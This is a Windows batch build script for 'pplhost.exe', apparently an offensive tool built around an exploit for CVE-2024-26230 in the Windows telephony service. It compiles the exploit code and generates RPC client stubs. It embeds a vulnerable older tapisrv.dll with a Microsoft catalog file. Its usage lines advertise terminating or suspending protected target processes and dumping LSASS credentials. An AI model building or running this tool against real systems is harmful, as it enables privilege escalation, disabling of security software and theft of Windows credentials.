@echo off
setlocal enabledelayedexpansion

:: ===========================================================================
:: pplhost one-shot build  ->  pplhost.exe
::
::   build.bat [<out_exe>]
::
:: Prereqs: VS2022 (any edition) + Windows SDK.
:: ===========================================================================

set "ROOT=%~dp0"
set "ROOT=%ROOT:~0,-1%"
set "EXP_DIR=%ROOT%\CVE-2024-26230\exp"
set "LDR_DIR=%ROOT%\PPLhost"
set "OBJ_DIR=%ROOT%\obj"
set "BLOB_DIR=%ROOT%\CVE-2024-26230\old_tapisrv\2022\tapisrv.dll"
set "VULN_DLL=%BLOB_DIR%\tapisrv.dll"
set "VULN_CAT=%BLOB_DIR%\Microsoft-Windows-Client-Features-Package0213~31bf3856ad364e35~amd64~~10.0.22621.1702.cat"

if "%~1"=="" ( set "OUT_EXE=pplhost.exe" ) else ( set "OUT_EXE=%~1" )
echo [*] output : %ROOT%\%OUT_EXE%
echo.

:: ----------------------------------------------------------------- vcvars --
where cl.exe >nul 2>&1
if errorlevel 1 (
    set "VSWHERE=%ProgramFiles(x86)%\Microsoft Visual Studio\Installer\vswhere.exe"
    if not exist "!VSWHERE!" (
        echo [-] cl.exe not on PATH and vswhere.exe not found.
        echo     Run from a "x64 Native Tools" prompt, or install VS2022.
        exit /b 1
    )
    for /f "usebackq tokens=*" %%i in (`"!VSWHERE!" -latest -products * -requires Microsoft.VisualStudio.Component.VC.Tools.x86.x64 -property installationPath`) do (
        set "VSINSTALL=%%i"
    )
    if not defined VSINSTALL (
        echo [-] vswhere found no VC++ toolset.
        exit /b 1
    )
    set "VCVARS=!VSINSTALL!\VC\Auxiliary\Build\vcvars64.bat"
    if not exist "!VCVARS!" (
        echo [-] vcvars64.bat not found at "!VCVARS!"
        exit /b 1
    )
    echo [*] initializing MSVC x64 environment...
    call "!VCVARS!" >nul
)

:: ----------------------------------------------------------------- inputs --
if not exist "%VULN_CAT%" (
    echo [-] missing prebuilt MS catalog: %VULN_CAT%
    exit /b 1
)
if not exist "%VULN_DLL%" (
    echo [-] missing prebuilt vulnerable tapisrv.dll: %VULN_DLL%
    exit /b 1
)
if not exist "%OBJ_DIR%" mkdir "%OBJ_DIR%"

:: =====================================================================
:: [1/3] midl -> RPC client stubs
:: =====================================================================
echo [== 1/3 midl ==]
pushd "%EXP_DIR%"
midl /nologo /target NT60 /char unsigned ^
     /header tapsrv_h.h /cstub tapsrv_c.c /sstub nul ^
     tapsrv.idl >nul
if errorlevel 1 ( echo [-] midl failed. & popd & exit /b 1 )
popd

:: =====================================================================
:: [2/3] rc -> embedded catalog + vulnerable DLL
:: =====================================================================
echo [== 2/3 rc ==]
pushd "%LDR_DIR%"
rc /nologo /fo "%OBJ_DIR%\pplhost_loader.res" pplhost_loader.rc
if errorlevel 1 ( echo [-] rc failed. & popd & exit /b 1 )
popd

:: =====================================================================
:: [3/3] cl -> single pplhost.exe
:: =====================================================================
echo [== 3/3 cl ==]
cl /nologo /W3 /O2 /EHsc /MT ^
   /I"%EXP_DIR%" ^
   /Fo"%OBJ_DIR%\\" ^
   "%LDR_DIR%\pplhost_loader.cpp" ^
   "%EXP_DIR%\exp.cpp" ^
   "%EXP_DIR%\tapsrv_c.c" ^
   "%OBJ_DIR%\pplhost_loader.res" ^
   /link rpcrt4.lib advapi32.lib wintrust.lib crypt32.lib ^
   /OUT:"%ROOT%\%OUT_EXE%"
if errorlevel 1 ( echo [-] cl failed. & exit /b 1 )

echo.
echo [+] build complete: %ROOT%\%OUT_EXE%
echo     %OUT_EXE% [--rerun] terminate  ^<target_process^>
echo     %OUT_EXE% [--rerun] suspend    ^<target_process^>
echo     %OUT_EXE% [--rerun] dump_lsass
endlocal
exit /b 0
